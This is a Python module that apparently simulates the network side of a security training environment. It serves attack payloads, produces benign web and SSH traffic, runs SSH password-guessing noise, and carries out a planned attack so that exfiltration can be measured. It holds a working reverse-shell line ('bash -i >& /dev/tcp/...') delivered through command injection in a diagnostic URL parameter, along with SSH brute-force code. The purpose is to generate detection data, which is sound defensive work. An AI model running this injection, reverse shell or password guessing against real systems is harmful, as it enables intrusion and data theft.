"""The outside world of a gym episode. Runs (untraced) in the world network
namespace, where every IPv4 address is local.

Roles:
  * sink: answers every "internet"/internal endpoint the sandbox talks to
    (HTTP on any IP, raw TCP C2 ports, DNS over UDP), serves attack payloads,
    and records every received byte for exfiltration ground truth;
  * benign traffic: web clients hitting the app, admin/dev SSH sessions;
  * attacker: executes the attack plan through a real channel (stolen SSH key,
    web command injection, reverse shell) and timestamps each step with
    CLOCK_MONOTONIC, the clock used by the tracer, so the distillation step can
    cut the event stream into primitives.

Protocol with the launcher: prints "ready" when listeners are up, waits for
"go" on stdin, writes operator.json at the end.
"""
from __future__ import annotations

import asyncio
import base64
import binascii
import gzip
import io
import json
import os
import random
import re
import shlex
import subprocess
import sys
import tarfile
import time
import urllib.parse
import zlib
from pathlib import Path

from .scenarios import payload_bytes

HTTP_PORTS = (80, 443, 8080, 8443, 9100, 8000, 8081)
RAW_PORTS = (21, 22, 23, 25, 445, 1337, 2222, 3306, 3333, 3389, 4443, 4444, 5432, 5555, 6379, 6667, 7777,
             8888, 9001, 9999, 31337)
MAX_CAPTURE = 64 << 20
SSH_OPTS = ["-T", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR",
            "-o", "BatchMode=yes", "-o", "ConnectTimeout=5", "-o", "ServerAliveInterval=5"]


def mono_ns() -> int:
    return time.monotonic_ns()


class Capture:
    def __init__(self, cid: int, proto: str, src: str, dst: str, port: int):
        self.cid, self.proto, self.src, self.dst, self.port = cid, proto, src, dst, port
        self.t0 = mono_ns()
        self.buf = bytearray()
        self.request = ""

    def add(self, data: bytes) -> None:
        room = MAX_CAPTURE - len(self.buf)
        if room > 0:
            self.buf += data[:room]

    def meta(self) -> dict:
        return {"id": self.cid, "proto": self.proto, "src": self.src, "dst": self.dst, "port": self.port,
                "t_ns": self.t0, "bytes": len(self.buf), "request": self.request[:200]}


class Operator:
    def __init__(self, cfg: dict):
        self.cfg = cfg
        self.w = cfg["world"]
        self.plan = cfg["plan"]
        self.tag = cfg["tag"]
        self.out = Path(cfg["out"])
        self.rng = random.Random(self.plan.get("seed", 0))
        self.caps: list[Capture] = []
        self.steps: list[dict] = []
        self.sessions: list[dict] = []
        self.web: dict[str, int] = {}
        self.t_go = 0
        self.deadline = 0.0
        self.revshell_q: asyncio.Queue | None = None
        self.errors: list[str] = []

    # ------------------------------------------------------------------ sink
    def _cap(self, proto: str, src: str, dst: str, port: int) -> Capture:
        c = Capture(len(self.caps), proto, src, dst, port)
        self.caps.append(c)
        return c

    async def _http(self, r: asyncio.StreamReader, wr: asyncio.StreamWriter) -> None:
        src = wr.get_extra_info("peername")[0]
        dst, port = wr.get_extra_info("sockname")[:2]
        cap = self._cap("http", src, dst, port)
        try:
            while True:
                head = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 30)
                cap.add(head)
                lines = head.decode("latin-1").split("\r\n")
                req = lines[0]
                cap.request = cap.request or req
                hdr = {k.lower(): v.strip() for k, _, v in (l.partition(":") for l in lines[1:] if l)}
                body = b""
                if "content-length" in hdr:
                    n = int(hdr["content-length"])
                    while len(body) < n:
                        chunk = await asyncio.wait_for(r.read(min(1 << 20, n - len(body))), 60)
                        if not chunk:
                            break
                        body += chunk
                        cap.add(chunk)
                elif hdr.get("transfer-encoding", "").lower() == "chunked":
                    while True:
                        sz = int((await r.readline()).strip() or b"0", 16)
                        if sz == 0:
                            await r.readline()
                            break
                        chunk = await r.readexactly(sz)
                        await r.readline()
                        body += chunk
                        cap.add(chunk)
                if hdr.get("expect", "").lower() == "100-continue" and not body:
                    pass
                parts = req.split()
                path = parts[1] if len(parts) > 1 else "/"
                payload = payload_bytes(path, self.w, self.plan)
                if payload is None:
                    if port == 9100:
                        payload = b"ok\n"
                    elif dst == "192.0.2.20":
                        payload = json.dumps({"rates": {"EUR": 1.0, "USD": round(self.rng.uniform(1.05, 1.12), 4)}}).encode()
                    else:
                        payload = b"OK\n"
                resp = (f"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Length: {len(payload)}\r\n"
                        f"Content-Type: application/octet-stream\r\nConnection: keep-alive\r\n\r\n").encode() + payload
                wr.write(resp)
                await wr.drain()
                if hdr.get("connection", "").lower() == "close":
                    break
        except (asyncio.IncompleteReadError, asyncio.TimeoutError, ConnectionError, ValueError, asyncio.LimitOverrunError):
            pass
        finally:
            wr.close()

    async def _raw(self, r: asyncio.StreamReader, wr: asyncio.StreamWriter) -> None:
        src = wr.get_extra_info("peername")[0]
        dst, port = wr.get_extra_info("sockname")[:2]
        if self.revshell_q is not None and port == self.plan.get("attack", {}).get("c2_port") and \
                dst == self.plan["attack"].get("c2"):
            await self.revshell_q.put((r, wr))
            return
        cap = self._cap("tcp", src, dst, port)
        try:
            if port in (22, 2222):
                # banner, read the client's banner and KEXINIT, then drop: clients fail fast
                # as against a host that rejects them, instead of hanging in key exchange
                wr.write(b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6\r\n")
                await wr.drain()
                d = await asyncio.wait_for(r.read(4096), 5)
                cap.add(d)
                return
            elif port == 21:
                wr.write(b"220 (vsFTPd 3.0.5)\r\n")
            elif port == 25:
                wr.write(b"220 mail.example ESMTP Postfix\r\n")
            elif port == 6379:
                pass
            await wr.drain()
            while True:
                d = await asyncio.wait_for(r.read(1 << 16), 120)
                if not d:
                    break
                cap.add(d)
                if port == 3333:  # stratum-like pool
                    wr.write(b'{"id":1,"result":{"job":{"blob":"00","target":"ffff"}},"error":null}\n')
                    await wr.drain()
        except (asyncio.TimeoutError, ConnectionError):
            pass
        finally:
            wr.close()

    class _Udp(asyncio.DatagramProtocol):
        def __init__(self, op: "Operator"):
            self.op = op
            self.tr = None

        def connection_made(self, tr):
            self.tr = tr

        def datagram_received(self, data, addr):
            # one capture per source: a DNS tunnel is a sequence of datagrams, decoded in order
            caps = self.op.__dict__.setdefault("_udp_caps", {})
            cap = caps.get(addr[0])
            if cap is None:
                cap = caps[addr[0]] = self.op._cap("udp", addr[0], "0.0.0.0", 53)
            cap.add(data)
            if len(data) > 12:  # minimal DNS answer: echo the question, NXDOMAIN
                resp = data[:2] + b"\x81\x83" + data[4:6] + b"\x00\x00\x00\x00\x00\x00" + data[12:]
                self.tr.sendto(resp, addr)

    async def start_sink(self) -> None:
        for p in HTTP_PORTS:
            await asyncio.start_server(self._http, "0.0.0.0", p, reuse_address=True, limit=1 << 20)
        a = self.plan.get("attack") or {}
        extra = {a["c2_port"] + k for k in range(5)} if a.get("c2_port") else set()
        for p in sorted(set(RAW_PORTS) | extra - set(HTTP_PORTS)):
            await asyncio.start_server(self._raw, "0.0.0.0", p, reuse_address=True)
        loop = asyncio.get_running_loop()
        await loop.create_datagram_endpoint(lambda: self._Udp(self), local_addr=("0.0.0.0", 53))

    # ------------------------------------------------------------------ benign web clients
    def _app_target(self) -> tuple[str, int]:
        return (self.w["ip"], 80) if "nginx" in self.w["services"] else (self.w["ip"], 8000)

    async def _http_req(self, method: str, path: str, body: bytes = b"", src: str | None = None,
                        headers: dict | None = None, timeout: float = 30) -> tuple[int, bytes]:
        host, port = self._app_target()
        r, wr = await asyncio.wait_for(asyncio.open_connection(host, port, local_addr=(src, 0) if src else None), 5)
        h = {"Host": self.w["hostname"], "User-Agent": self.rng.choice(
            ["Mozilla/5.0 (X11; Linux x86_64)", "curl/8.5.0", "python-requests/2.31", "Mozilla/5.0 (Macintosh)"]),
             "Connection": "close", "Content-Length": str(len(body))}
        h.update(headers or {})
        req = f"{method} {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n"
        wr.write(req.encode() + body)
        await wr.drain()
        data = await asyncio.wait_for(r.read(), timeout)
        wr.close()
        code = int(data.split(b" ", 2)[1]) if data.startswith(b"HTTP/") else 0
        return code, data.split(b"\r\n\r\n", 1)[-1]

    async def benign_web(self) -> None:
        if "app" not in self.w["services"]:
            return
        rate = self.plan["benign"].get("web_rps", 1.0)
        srcs = self.w["benign_ext_ips"] + [f"100.{self.rng.randint(64, 127)}.{self.rng.randint(0, 255)}.{self.rng.randint(2, 254)}"
                                           for _ in range(6)]
        mix = [("GET", "/", 20), ("GET", "/api/items?limit=20", 25), ("GET", "/api/user/{n}", 15),
               ("GET", "/static/x.css", 8), ("POST", "/api/login", 10), ("POST", "/upload?name=img{n}.jpg", 4),
               ("POST", "/api/order", 8), ("GET", "/export", 1), ("GET", "/api/partner", 3), ("GET", "/api/cache?k=c{n}", 5),
               ("GET", "/admin/diag?host=10.0.0.5", 1), ("GET", "/health", 6)]
        tot = sum(m[2] for m in mix)
        while time.monotonic() < self.deadline:
            await asyncio.sleep(self.rng.expovariate(rate))
            x = self.rng.uniform(0, tot)
            for meth, path, wgt in mix:
                x -= wgt
                if x <= 0:
                    break
            path = path.format(n=self.rng.randint(1, 400))
            body = b""
            if path == "/api/login":
                body = json.dumps({"email": f"u{self.rng.randint(1, 500)}@corp.example", "password": "x" * 8}).encode()
            elif path.startswith("/upload"):
                body = os.urandom(self.rng.randint(500, 50_000))
            try:
                code, _ = await self._http_req(meth, path, body, src=self.rng.choice(srcs))
                self.web[str(code)] = self.web.get(str(code), 0) + 1
            except (OSError, asyncio.TimeoutError):
                self.web["err"] = self.web.get("err", 0) + 1

    # ------------------------------------------------------------------ shell sessions
    async def _ssh_session(self, user: str, key: str, src: str, evil: bool):
        args = ["ssh", *SSH_OPTS, "-i", key, "-b", src, f"{user}@{self.w['ip']}", "bash", "-s"]
        p = await asyncio.create_subprocess_exec(*args, stdin=asyncio.subprocess.PIPE, stdout=asyncio.subprocess.PIPE,
                                                 stderr=asyncio.subprocess.PIPE)
        # the marker is printed with printf so that the literal never appears in an echoed input line
        p.stdin.write(b"printf '__SGYM_%s__ %d\\n' PID $$\n")
        await p.stdin.drain()
        while True:
            line = await asyncio.wait_for(p.stdout.readline(), 20)
            if not line:
                err = (await p.stderr.read()).decode("utf-8", "replace").strip()
                raise ConnectionError(f"ssh {user}@{self.w['ip']} closed before the session started: {err[-300:]}")
            if line.startswith(b"__SGYM_PID__"):
                pid = int(line.split()[1])
                break
        if evil:
            self._mark_evil(pid)
        return p, pid

    def _mark_evil(self, nspid: int) -> None:
        """Move a sandbox process (pid as seen inside the sandbox) into the evil cgroup."""
        target = os.readlink(f"/proc/{self.cfg['sb_pid']}/ns/pid_for_children")
        for d in os.listdir("/proc"):
            if not d.isdigit():
                continue
            try:
                if os.readlink(f"/proc/{d}/ns/pid") != target:
                    continue
                for line in open(f"/proc/{d}/status"):
                    if line.startswith("NSpid:"):
                        if int(line.split()[-1]) == nspid:
                            with open(self.cfg["cg_evil"], "w") as f:
                                f.write(d)
                            return
                        break
            except (FileNotFoundError, ProcessLookupError, PermissionError):
                continue
        raise ProcessLookupError(f"sandbox pid {nspid} not found")

    async def _session_cmd(self, p, n: int, cmd: str, timeout: float) -> tuple[bool, str]:
        marker = f"__SGYM_D_{n}__"
        p.stdin.write(f"{{ {cmd}\n}} </dev/null 2>&1; printf '__SGYM_%s_{n}__ %d\\n' D $?\n".encode())
        await p.stdin.drain()
        out = []
        end = time.monotonic() + timeout
        while True:
            line = await asyncio.wait_for(p.stdout.readline(), max(0.1, end - time.monotonic()))
            if not line:
                return False, "".join(out)
            s = line.decode("utf-8", "replace")
            k = s.find(marker)
            if k >= 0:  # a reverse shell may prefix the marker with its prompt
                return s[k + len(marker):].strip() == "0", "".join(out)
            if len(out) < 200:
                out.append(s)

    async def benign_sessions(self) -> None:
        async def one(s: dict) -> None:
            await asyncio.sleep(max(0.0, s["t"] - (time.monotonic() - self.t_go_s)))
            u = s["user"]
            key = self.w["keys"]["__admin__"]
            rec = {"user": u, "t_start_ns": mono_ns(), "cmds": 0, "ok": 0}
            try:
                p, pid = await self._ssh_session(u, key, self.rng.choice(self.w["benign_ext_ips"][:1] + ["10.0.0.9"]), False)
                rec["pid"] = pid
                for i, (cmd, think) in enumerate(s["program"]):
                    if time.monotonic() > self.deadline:
                        break
                    ok, _ = await self._session_cmd(p, i, cmd, 60)
                    rec["cmds"] += 1
                    rec["ok"] += int(ok)
                    await asyncio.sleep(think)
                p.stdin.close()
                await asyncio.wait_for(p.wait(), 5)
            except (OSError, asyncio.TimeoutError, ConnectionError) as e:
                rec["error"] = repr(e)
                self.errors.append(f"benign session {u}: {e!r}")
            rec["t_end_ns"] = mono_ns()
            self.sessions.append(rec)

        await asyncio.gather(*(one(s) for s in self.plan["benign"].get("sessions", [])))

    # ------------------------------------------------------------------ internet ssh noise
    async def ssh_noise(self) -> None:
        """Version scanners and password guessers from internet addresses (benign background)."""
        askpass = self.out / "askpass.sh"
        askpass.write_text("#!/bin/sh\nprintf '%s\\n' \"$SGYM_PW\"\n")
        askpass.chmod(0o700)
        log = []

        async def banner(src: str) -> bool:
            r, wr = await asyncio.wait_for(asyncio.open_connection(self.w["ip"], 22, local_addr=(src, 0)), 5)
            try:
                await asyncio.wait_for(r.readline(), 5)
                wr.write(self.rng.choice([b"SSH-2.0-Go\r\n", b"SSH-2.0-libssh_0.9.6\r\n", b"SSH-2.0-ZGrab ZGrab SSH Survey\r\n"]))
                await wr.drain()
                await asyncio.wait_for(r.read(256), 3)
                return True
            finally:
                wr.close()

        async def guess(src: str, user: str, pw: str) -> int:
            env = dict(os.environ, SSH_ASKPASS=str(askpass), SSH_ASKPASS_REQUIRE="force", DISPLAY=":0", SGYM_PW=pw)
            p = await asyncio.create_subprocess_exec(
                "setsid", "ssh", "-T", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                "-o", "LogLevel=ERROR", "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1",
                "-o", "PreferredAuthentications=password,keyboard-interactive", "-o", "ConnectTimeout=4",
                "-b", src, f"{user}@{self.w['ip']}", "true",
                stdin=asyncio.subprocess.DEVNULL, stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
                env=env)
            try:
                return await asyncio.wait_for(p.wait(), 15)
            except asyncio.TimeoutError:
                p.kill()
                return -1

        async def one(b: dict) -> None:
            await asyncio.sleep(max(0.0, b["t"] - (time.monotonic() - self.t_go_s)))
            rec = {"src": b["src"], "kind": b["kind"], "t_start_ns": mono_ns(), "tries": 0, "accepted": 0, "errors": 0}
            sem = asyncio.Semaphore(b["parallel"])

            async def att(u, pw):
                async with sem:
                    if time.monotonic() > self.deadline:
                        return
                    try:
                        if b["kind"] == "banner":
                            await banner(b["src"])
                        else:
                            rc = await guess(b["src"], u, pw)
                            rec["accepted"] += int(rc == 0)
                    except (OSError, asyncio.TimeoutError, ConnectionError):
                        rec["errors"] += 1
                    rec["tries"] += 1
                    await asyncio.sleep(b["gap_s"])
            await asyncio.gather(*(att(u, pw) for u, pw in b["attempts"]))
            rec["t_end_ns"] = mono_ns()
            log.append(rec)

        try:
            await asyncio.gather(*(one(b) for b in self.plan["benign"].get("ssh_noise", [])))
        finally:
            self.ssh_noise_log = log

    # ------------------------------------------------------------------ attacker
    async def attack(self) -> None:
        a = self.plan.get("attack")
        if not a:
            return
        await asyncio.sleep(max(0.0, a["t"] - (time.monotonic() - self.t_go_s)))
        ch = a["channel"]
        src = a["src"]
        p = None
        if ch == "ssh":
            try:
                p, pid = await self._ssh_session(a["user"], self.w["keys"][a["user"]], src, True)
            except (OSError, asyncio.TimeoutError, ConnectionError) as e:
                self.errors.append(f"attack ssh: {e!r}")
                return
        elif ch == "revshell":
            self.revshell_q = asyncio.Queue()
            launch = (f"setsid bash -c 'bash -i >& /dev/tcp/{a['c2']}/{a['c2_port']} 0>&1' >/dev/null 2>&1 &")
            t0 = mono_ns()
            await self._inject(launch, src)
            try:
                r, wr = await asyncio.wait_for(self.revshell_q.get(), 15)
            except asyncio.TimeoutError:
                self.errors.append("reverse shell never connected back")
                self.steps.append({"stage": "initial_access", "prim": "exec.revshell", "t_start_ns": t0,
                                   "t_end_ns": mono_ns(), "ok": False})
                return
            self.steps.append({"stage": "initial_access", "prim": "exec.revshell", "t_start_ns": t0,
                               "t_end_ns": mono_ns(), "ok": True})
            p = _SockShell(r, wr)
        for i, st in enumerate(a["steps"]):
            if time.monotonic() > self.deadline:
                break
            t0 = mono_ns()
            ok, out = False, ""
            try:
                if ch == "webshell":
                    ok, out = await self._inject(st["cmd"], src)
                else:
                    ok, out = await self._session_cmd(p, i, st["cmd"], st.get("timeout", 90))
            except (OSError, asyncio.TimeoutError, ConnectionError) as e:
                self.errors.append(f"attack step {st['prim']}: {e!r}")
            # a missing tool can leave a zero exit status (e.g. an empty for-loop over its output)
            if ok and re.search(r": command not found$", out or "", re.M):
                ok = False
            self.steps.append({"stage": st["stage"], "prim": st["prim"], "params": st.get("params", {}),
                               "t_start_ns": t0, "t_end_ns": mono_ns(), "ok": ok, "out": out[-400:]})
            await asyncio.sleep(st.get("think", 1.0))
        if p is not None:
            try:
                p.stdin.close()
            except Exception:
                pass

    async def _inject(self, cmd: str, src: str) -> tuple[bool, str]:
        host = "127.0.0.1;" + cmd + " #"
        path = "/admin/diag?host=" + urllib.parse.quote(host, safe="")
        code, body = await self._http_req("GET", path, src=src, headers={"X-Request-Tag": self.tag}, timeout=120)
        return code == 200, body.decode("utf-8", "replace")

    # ------------------------------------------------------------------ main
    async def main(self) -> None:
        await self.start_sink()
        print("ready", flush=True)
        loop = asyncio.get_running_loop()
        line = await loop.run_in_executor(None, sys.stdin.readline)
        if line.strip() != "go":
            return
        self.t_go = mono_ns()
        self.t_go_s = time.monotonic()
        self.deadline = self.t_go_s + self.plan["duration_s"]
        await asyncio.sleep(self.plan.get("warmup_s", 1.5))  # services come up
        tasks = [asyncio.create_task(self.benign_web()), asyncio.create_task(self.benign_sessions()),
                 asyncio.create_task(self.ssh_noise()), asyncio.create_task(self.attack())]
        await asyncio.wait(tasks, timeout=self.plan["duration_s"] + 5)
        rest = self.deadline - time.monotonic()
        if rest > 0:
            await asyncio.sleep(rest)
        for t in tasks:
            t.cancel()
        self.finish()

    def finish(self) -> None:
        cap_dir = self.out / "captures"
        cap_dir.mkdir(exist_ok=True)
        for c in self.caps:
            if c.buf:
                (cap_dir / f"{c.cid}.bin").write_bytes(bytes(c.buf))
        exfil = verify_exfil(self.caps, self.w["secrets"], self.plan, self.w)
        res = {"episode": self.cfg["episode"], "t_go_ns": self.t_go, "t_end_ns": mono_ns(), "steps": self.steps,
               "sessions": self.sessions, "web": self.web, "captures": [c.meta() for c in self.caps],
               "exfil": exfil, "errors": self.errors, "ssh_noise": getattr(self, "ssh_noise_log", [])}
        (self.out / "operator.json").write_text(json.dumps(res))


class _SockShell:
    """Reverse-shell connection with the stdin/stdout interface of an ssh process."""

    class _W:
        def __init__(self, wr):
            self.wr = wr

        def write(self, b):
            self.wr.write(b)

        async def drain(self):
            await self.wr.drain()

        def close(self):
            self.wr.close()

    def __init__(self, r, wr):
        self.stdout = r
        self.stdin = self._W(wr)


# ---------------------------------------------------------------------- exfil ground truth

_B64RUN = re.compile(rb"[A-Za-z0-9+/=\r\n]{64,}")
_HEXLABEL = re.compile(rb"((?:[0-9a-fA-F]{2}){4,})\.")  # hex label in front of a domain (DNS tunnels)


def _expand(data: bytes, password: str | None, depth: int = 0) -> list[bytes]:
    """All decodings of a captured stream an attacker could have used."""
    out = [data]
    if depth > 3 or not data:
        return out
    if b"\r\n\r\n" in data[:8192] and data[:4] in (b"POST", b"PUT ", b"GET "):
        out += _expand(data.split(b"\r\n\r\n", 1)[1], password, depth + 1)
    if data[:2] == b"\x1f\x8b":
        try:
            out += _expand(gzip.decompress(data), password, depth + 1)
        except (OSError, EOFError, zlib.error):
            pass
    if len(data) > 512 and data[257:262] == b"ustar":
        try:
            with tarfile.open(fileobj=io.BytesIO(data)) as t:
                for m in t.getmembers():
                    f = t.extractfile(m)
                    if f:
                        out += _expand(f.read(), password, depth + 1)
        except (tarfile.TarError, OSError, EOFError):
            pass
    if data[:8] == b"Salted__" and password:
        p = subprocess.run(["openssl", "enc", "-d", "-aes-256-cbc", "-pbkdf2", "-pass", f"pass:{password}"],
                           input=data, capture_output=True)
        if p.returncode == 0:
            out += _expand(p.stdout, password, depth + 1)
    for m in _B64RUN.findall(data[:MAX_CAPTURE]):
        try:
            dec = base64.b64decode(re.sub(rb"[\r\n]", b"", m) + b"===", validate=False)
            if dec:
                out += _expand(dec, password, depth + 1)
        except (binascii.Error, ValueError):
            pass
    labels = _HEXLABEL.findall(data[:MAX_CAPTURE])
    if len(labels) >= 2:  # DNS labels carrying hex chunks, in query order
        hexes = b"".join(labels)
        try:
            out += _expand(binascii.unhexlify(hexes[: len(hexes) // 2 * 2]), password, depth + 1)
        except binascii.Error:
            pass
    return out


def verify_exfil(caps: list[Capture], secrets: list[dict], plan: dict, world: dict) -> dict:
    a = plan.get("attack") or {}
    pw = a.get("enc_password")
    ext = lambda ip: not ip.startswith("10.")  # noqa: E731
    # benign destinations (backups, monitoring) are not exfiltration, but are reported
    blob_ext, blob_int = [], []
    for c in caps:
        if not c.buf:
            continue
        (blob_ext if ext(c.dst) or c.dst == "0.0.0.0" else blob_int).extend(_expand(bytes(c.buf), pw))
    if any(c.proto == "udp" for c in caps):  # DNS tunnels: join all queries in order
        q = b"".join(bytes(c.buf[12:]) for c in caps if c.proto == "udp")
        blob_ext.extend(_expand(q, pw))
    res = {}
    for s in secrets:
        hit_e = any(any(n.encode() in b for b in blob_ext) for n in s["needles"])
        hit_i = any(any(n.encode() in b for b in blob_int) for n in s["needles"])
        res[s["path"]] = {"external": hit_e, "internal": hit_i, "kind": s["kind"]}
    return res


def main() -> int:
    cfg = json.loads(Path(sys.argv[1]).read_text())
    asyncio.run(Operator(cfg).main())
    return 0


if __name__ == "__main__":
    sys.exit(main())
